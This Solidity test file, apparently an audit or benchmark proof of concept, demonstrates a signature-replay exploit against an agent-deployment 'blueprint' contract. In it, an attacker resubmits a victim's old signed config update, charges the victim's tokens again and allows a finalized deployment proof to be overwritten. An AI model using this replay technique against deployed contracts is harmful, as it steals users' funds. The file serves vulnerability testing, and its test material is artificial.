// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L15_r1 is ExhibitHarness {
    uint256 internal constant ALICE_PK = 0xA11CE;
    uint256 internal constant UPDATE_COST = 100;
    address internal alice;
    address internal bob = address(0xB0B);

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);

        _setupPayment();
        _fundAlice();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        bytes32 pid = keccak256("exploit-project");
        bytes32 req = _createAgent(pid);

        _submitProof(pid, req, "proof1");
        assertEq(_statusOf(req), 5, "expected GeneratedProof before first update");

        bytes memory sig = _signUpdate(pid, "config1");

        // Alice's legitimate signed update.
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config1", sig);
        assertEq(_statusOf(req), 2, "first update did not reset to Pickup");

        // Worker finalizes again so the replay targets GeneratedProof.
        _submitProof(pid, req, "proof2");
        assertEq(_statusOf(req), 5, "expected GeneratedProof before replay");

        uint256 balBefore = mockToken.balanceOf(alice);

        // Bob replays Alice's old signature.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config1", sig);

        assertEq(mockToken.balanceOf(alice), balBefore - UPDATE_COST, "replay did not charge victim again");
        assertEq(_statusOf(req), 2, "replay did not reset status to Pickup");

        // Worker can overwrite the finalized proof after replay.
        _submitProof(pid, req, "proof3");
        assertEq(blueprint.getDeploymentProof(req), "proof3", "proof not overwritten after replay");

        // Owner recovery path does not clear the persisted deployment proof.
        blueprint.resetAgentCreationStatus(alice, 0);
        assertEq(blueprint.getDeploymentProof(req), "proof3", "admin reset unexpectedly cleared proof");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000);
    }

    function _createAgent(bytes32 pid) private returns (bytes32 req) {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(pid, "proposal", workerAddress, "server", address(mockToken));
    }

    function _submitProof(bytes32 pid, bytes32 req, string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, req, proof);
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _statusOf(bytes32 req) private view returns (uint8 st) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        require(ok, "status call failed");
        (uint256 raw, ) = abi.decode(data, (uint256, address));
        st = uint8(raw);
    }
}
